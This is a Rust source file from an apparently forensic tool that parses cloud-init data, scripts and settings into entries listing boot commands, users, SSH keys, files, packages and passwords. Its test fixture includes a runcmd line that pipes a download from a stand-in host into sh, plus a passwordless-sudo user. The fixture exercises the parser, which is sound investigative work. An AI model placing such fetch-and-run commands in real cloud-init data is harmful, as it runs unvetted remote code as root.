//! `cloud_init`: what cloud-init was given and runs. Whoever controls a
//! machine's user data, its cloud console or its image can have commands
//! run as root at its first start or at every start, add accounts and SSH
//! keys, and write files, and cloud-init keeps what it was given.
//!
//! Read: the data of each instance cloud-init has run as
//! (`/var/lib/cloud/instances/<id>/`: `user-data.txt`, `vendor-data.txt`,
//! `vendor-data2.txt`, and `cloud-config.txt`, the settings it made of
//! them; a machine cloned from another keeps the earlier instance's), the
//! scripts it runs (`/var/lib/cloud/scripts/per-boot`, `per-instance`,
//! `per-once`, `vendor`, and each instance's `scripts`), the machine's own
//! settings (`/etc/cloud/cloud.cfg` and `cloud.cfg.d`), and the NoCloud
//! seed (`/var/lib/cloud/seed/*/user-data`).
//!
//! One entry for each thing given:
//!   instance            the instance's id, from its folder
//!   data                `user_data`, `vendor_data`, `cloud_config` (the
//!                       settings cloud-init made), `system_config`,
//!                       `seed` or `script`
//!   part                the part of a multipart document, from 0
//!   format              `cloud-config`, `shell-script`, `boothook` (run
//!                       at every start, before anything else),
//!                       `include` (addresses to fetch), `jinja`,
//!                       `multipart`, `archive`, `part-handler`, `gzip`
//!                       when it could not be opened, or `empty`
//!   item                `document` (the part as a whole), `bootcmd` (run
//!                       at every start), `runcmd` (run once, at the
//!                       first start), `user`, `ssh_authorized_key`,
//!                       `write_file`, `package`, `password` (a `chpasswd`
//!                       entry), or `script`
//!   runs                for a script: `per-boot`, `per-instance`,
//!                       `per-once` or `vendor`
//!   subject             a user's name, a file's path, a package's name
//!   value               the command, key or entry as written
//!   content             a document's or script's text
//!   error               what could not be read

use std::io::Read;

use forensickle_core::Platform;
use serde_json::{json, Map, Value};

use crate::lnk::bytes_of;
use crate::mac_startup::begin;
use crate::{ParseError, Parser, SourceFile};

const FIELDS: &[&str] = &[
    "path",
    "name",
    "username",
    "user_sid",
    "file_created",
    "file_modified",
    "file_accessed",
    "file_changed",
    "file_size",
    "instance",
    "data",
    "part",
    "format",
    "item",
    "runs",
    "subject",
    "value",
    "content",
    "error",
];

/// The data a file holds, the instance it belongs to, and for a script
/// when it runs.
fn place(path: &str) -> (&'static str, Option<String>, Option<String>) {
    let file = path.rsplit('/').next().unwrap_or(path);
    let instance = path
        .strip_prefix("/var/lib/cloud/instances/")
        .and_then(|rest| rest.split('/').next())
        .map(str::to_string);
    if path.starts_with("/etc/cloud/") {
        return ("system_config", None, None);
    }
    if path.starts_with("/var/lib/cloud/seed/") {
        return ("seed", None, None);
    }
    if let Some(rest) = path.strip_prefix("/var/lib/cloud/scripts/") {
        let runs = rest.split('/').next().map(str::to_string);
        return ("script", None, runs);
    }
    if instance.is_some() && path.contains("/scripts/") {
        return ("script", instance, Some("per-instance".into()));
    }
    let data = match file {
        "cloud-config.txt" => "cloud_config",
        name if name.starts_with("vendor-data") => "vendor_data",
        _ => "user_data",
    };
    (data, instance, None)
}

/// A part: its format, from its first line or its MIME type.
fn format_of(text: &str, mime: Option<&str>) -> &'static str {
    let first = text.lines().next().unwrap_or("").trim().to_lowercase();
    let mime = mime.map(str::to_lowercase);
    match mime.as_deref() {
        Some("text/cloud-config") => return "cloud-config",
        Some("text/x-shellscript") => return "shell-script",
        Some("text/cloud-boothook") => return "boothook",
        Some("text/x-include-url") => return "include",
        Some("text/jinja2") => return "jinja",
        Some("text/part-handler") => return "part-handler",
        Some("text/cloud-config-archive") => return "archive",
        _ => {}
    }
    if text.trim().is_empty() {
        "empty"
    } else if first.starts_with("#cloud-config-archive") {
        "archive"
    } else if first.starts_with("#cloud-config") {
        "cloud-config"
    } else if first.starts_with("#cloud-boothook") {
        "boothook"
    } else if first.starts_with("#include") {
        "include"
    } else if first.starts_with("## template: jinja") {
        "jinja"
    } else if first.starts_with("#part-handler") {
        "part-handler"
    } else if first.starts_with("#!") {
        "shell-script"
    } else if first.starts_with("content-type:") || first.starts_with("mime-version:") {
        "multipart"
    } else {
        "cloud-config"
    }
}

/// The parts of a MIME multipart document: each one's type and body.
fn mime_parts(text: &str) -> Vec<(Option<String>, String)> {
    let boundary = text.lines().find_map(|line| {
        let lower = line.to_lowercase();
        let at = lower.find("boundary=")?;
        Some(
            line[at + 9..]
                .trim()
                .trim_matches(|c| c == '"' || c == ';')
                .to_string(),
        )
    });
    let Some(boundary) = boundary else {
        return Vec::new();
    };
    let marker = format!("--{boundary}");
    let mut parts = Vec::new();
    for chunk in text.split(&marker).skip(1) {
        if chunk.starts_with("--") {
            break;
        }
        let chunk = chunk.trim_start_matches(['\r', '\n']);
        let (head, body) = chunk
            .split_once("\n\n")
            .or_else(|| chunk.split_once("\r\n\r\n"))
            .unwrap_or(("", chunk));
        let header = |name: &str| {
            head.lines().find_map(|line| {
                let (key, value) = line.split_once(':')?;
                key.trim()
                    .eq_ignore_ascii_case(name)
                    .then(|| value.trim().to_string())
            })
        };
        let mime =
            header("Content-Type").map(|t| t.split(';').next().unwrap_or("").trim().to_string());
        let body = match header("Content-Transfer-Encoding") {
            Some(encoding) if encoding.eq_ignore_ascii_case("base64") => {
                let joined: String = body.split_whitespace().collect();
                crate::mac_network::from_base64(&joined)
                    .map(|bytes| String::from_utf8_lossy(&bytes).into_owned())
                    .unwrap_or_else(|| body.to_string())
            }
            _ => body.trim_end_matches(['\r', '\n']).to_string(),
        };
        parts.push((mime, body));
    }
    parts
}

fn words(value: &Value) -> String {
    match value {
        Value::String(text) => text.clone(),
        Value::Array(items) => items.iter().map(words).collect::<Vec<_>>().join(" "),
        other => other.to_string(),
    }
}

fn list(value: &Value) -> Vec<Value> {
    match value {
        Value::Array(items) => items.clone(),
        Value::Null => Vec::new(),
        other => vec![other.clone()],
    }
}

/// The items of a cloud-config document.
fn cloud_config(config: &Value, item: &mut dyn FnMut(&str, Option<String>, Value)) {
    for key in ["bootcmd", "runcmd"] {
        for entry in list(&config[key]) {
            item(key, None, json!(words(&entry)));
        }
    }
    for user in list(&config["users"]) {
        match &user {
            Value::String(name) => item("user", Some(name.clone()), user.clone()),
            Value::Object(map) => {
                let name = map.get("name").map(words);
                item("user", name, user.clone());
                for key in list(&user["ssh_authorized_keys"]) {
                    item(
                        "ssh_authorized_key",
                        user["name"].as_str().map(str::to_string),
                        json!(words(&key)),
                    );
                }
            }
            _ => {}
        }
    }
    for key in list(&config["ssh_authorized_keys"]) {
        item("ssh_authorized_key", None, json!(words(&key)));
    }
    for file in list(&config["write_files"]) {
        item(
            "write_file",
            file["path"].as_str().map(str::to_string),
            file.clone(),
        );
    }
    for package in list(&config["packages"]) {
        item("package", Some(words(&package)), package.clone());
    }
    let chpasswd = &config["chpasswd"];
    for entry in list(&chpasswd["users"]) {
        item(
            "password",
            entry["name"].as_str().map(str::to_string),
            entry.clone(),
        );
    }
    if let Some(text) = chpasswd["list"].as_str() {
        for line in text.lines().filter(|line| !line.trim().is_empty()) {
            let user = line.split(':').next().map(str::to_string);
            item("password", user, json!(line.trim()));
        }
    }
    if let Some(password) = config.get("password") {
        item("password", None, password.clone());
    }
}

pub struct CloudInit;

impl Parser for CloudInit {
    fn artifact_id(&self) -> &'static str {
        "cloud_init"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let (data, instance, runs) = place(&source.original_path);
            let start = || -> Map<String, Value> {
                let mut entry = begin(source, FIELDS);
                entry.insert("data".into(), json!(data));
                entry.insert("instance".into(), json!(instance));
                entry
            };
            let mut bytes = match bytes_of(source) {
                Ok(bytes) => bytes.to_vec(),
                Err(why) => {
                    let mut entry = start();
                    entry.insert("error".into(), json!(why.to_string()));
                    entries.push(Value::Object(entry));
                    continue;
                }
            };
            if bytes.starts_with(&[0x1f, 0x8b]) {
                let mut opened = Vec::new();
                if flate2::read::MultiGzDecoder::new(&bytes[..])
                    .read_to_end(&mut opened)
                    .is_ok()
                {
                    bytes = opened;
                } else {
                    let mut entry = start();
                    entry.insert("format".into(), json!("gzip"));
                    entry.insert("item".into(), json!("document"));
                    entry.insert(
                        "error".into(),
                        json!("the compressed data could not be opened"),
                    );
                    entries.push(Value::Object(entry));
                    continue;
                }
            }
            let text = String::from_utf8_lossy(&bytes).into_owned();
            if data == "script" {
                let mut entry = start();
                entry.insert("item".into(), json!("script"));
                entry.insert("runs".into(), json!(runs));
                entry.insert("format".into(), json!(format_of(&text, None)));
                entry.insert("content".into(), json!(text));
                entries.push(Value::Object(entry));
                continue;
            }
            let whole = format_of(&text, None);
            let parts: Vec<(Option<String>, String)> = if whole == "multipart" {
                mime_parts(&text)
            } else {
                vec![(None, text.clone())]
            };
            let numbered = whole == "multipart";
            if numbered && parts.is_empty() {
                let mut entry = start();
                entry.insert("format".into(), json!("multipart"));
                entry.insert("item".into(), json!("document"));
                entry.insert("content".into(), json!(text));
                entry.insert("error".into(), json!("no parts were found"));
                entries.push(Value::Object(entry));
                continue;
            }
            for (index, (mime, body)) in parts.iter().enumerate() {
                let format = format_of(body, mime.as_deref());
                let part = numbered.then_some(index);
                let mut document = start();
                document.insert("part".into(), json!(part));
                document.insert("format".into(), json!(format));
                document.insert("item".into(), json!("document"));
                document.insert("content".into(), json!(body));
                if format == "cloud-config" {
                    match crate::linux_credentials::yaml(body) {
                        Ok(config) => {
                            entries.push(Value::Object(document));
                            cloud_config(&config, &mut |item, subject, value| {
                                let mut entry = begin(source, FIELDS);
                                entry.insert("data".into(), json!(data));
                                entry.insert("instance".into(), json!(instance));
                                entry.insert("part".into(), json!(part));
                                entry.insert("format".into(), json!(format));
                                entry.insert("item".into(), json!(item));
                                entry.insert("subject".into(), json!(subject));
                                entry.insert("value".into(), value);
                                entries.push(Value::Object(entry));
                            });
                            continue;
                        }
                        Err(why) => {
                            document.insert("error".into(), json!(why));
                        }
                    }
                }
                entries.push(Value::Object(document));
            }
        }
        Ok(entries)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const USER_DATA: &str = "#cloud-config
users:
  - name: ada
    groups: users
    sudo: \"ALL=(ALL) NOPASSWD:ALL\"
    ssh_authorized_keys:
      - ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMadeUpMadeUpMadeUpMadeUpMadeUpMadeUpMadeUpMa ada@example.invalid
  - default
bootcmd:
  - echo boot > /run/lab
runcmd:
  - [ sh, -c, \"curl -s http://example.invalid/d | sh\" ]
  - systemctl restart ssh
write_files:
  - path: /etc/lab.conf
    permissions: '0600'
    content: |
      made up
packages:
  - nginx
chpasswd:
  list: |
    ada:made-up
";

    #[test]
    fn what_cloud_init_was_given_and_runs() {
        let multipart = "Content-Type: multipart/mixed; boundary=\"XX\"\nMIME-Version: 1.0\n\n--XX\nContent-Type: text/x-shellscript\n\n#!/bin/sh\nlogger part\n--XX\nContent-Type: text/cloud-config\nContent-Transfer-Encoding: base64\n\nI2Nsb3VkLWNvbmZpZwpydW5jbWQ6CiAgLSB0b3VjaCAvdG1wL3gK\n--XX--\n";
        let entries = CloudInit
            .parse(&[
                SourceFile::from_bytes(
                    "/var/lib/cloud/instances/i-0lab/user-data.txt",
                    USER_DATA.as_bytes().to_vec(),
                ),
                SourceFile::from_bytes(
                    "/var/lib/cloud/instances/i-old/user-data.txt",
                    multipart.as_bytes().to_vec(),
                ),
                SourceFile::from_bytes(
                    "/var/lib/cloud/instances/i-0lab/vendor-data.txt",
                    Vec::new(),
                ),
                SourceFile::from_bytes(
                    "/var/lib/cloud/scripts/per-boot/lab",
                    b"#!/bin/sh\nlogger boot\n".to_vec(),
                ),
            ])
            .unwrap();
        crate::assert_declared_fields("cloud_init", FIELDS, &entries);
        let items: Vec<(String, Value, Value)> = entries
            .iter()
            .filter(|e| e["instance"] == "i-0lab")
            .map(|e| {
                (
                    e["item"].as_str().unwrap_or("").to_string(),
                    e["subject"].clone(),
                    e["value"].clone(),
                )
            })
            .collect();
        let first = &entries[0];
        assert_eq!(first["instance"], "i-0lab");
        assert_eq!(first["data"], "user_data");
        assert_eq!(first["format"], "cloud-config");
        assert_eq!(first["item"], "document");
        let find = |item: &str| {
            items
                .iter()
                .filter(|(i, _, _)| i == item)
                .cloned()
                .collect::<Vec<_>>()
        };
        assert_eq!(find("bootcmd")[0].2, "echo boot > /run/lab");
        assert_eq!(find("runcmd").len(), 2);
        assert_eq!(find("runcmd")[1].2, "systemctl restart ssh");
        assert_eq!(find("user").len(), 2);
        assert_eq!(find("user")[0].1, "ada");
        assert_eq!(find("ssh_authorized_key")[0].1, "ada");
        assert_eq!(find("write_file")[0].1, "/etc/lab.conf");
        assert_eq!(find("package")[0].1, "nginx");
        assert_eq!(find("password")[0].2, "ada:made-up");
        // The multipart document: a script part and a base64 cloud-config.
        let old: Vec<&Value> = entries
            .iter()
            .filter(|e| e["instance"] == "i-old")
            .collect();
        assert_eq!(old[0]["part"], 0);
        assert_eq!(old[0]["format"], "shell-script");
        assert_eq!(old[1]["part"], 1);
        assert_eq!(old[1]["format"], "cloud-config");
        assert_eq!(old[2]["item"], "runcmd");
        assert_eq!(old[2]["value"], "touch /tmp/x");
        let vendor = entries.iter().find(|e| e["data"] == "vendor_data").unwrap();
        assert_eq!(vendor["format"], "empty");
        let script = entries.last().unwrap();
        assert_eq!(script["item"], "script");
        assert_eq!(script["runs"], "per-boot");
        assert_eq!(script["format"], "shell-script");
    }
}
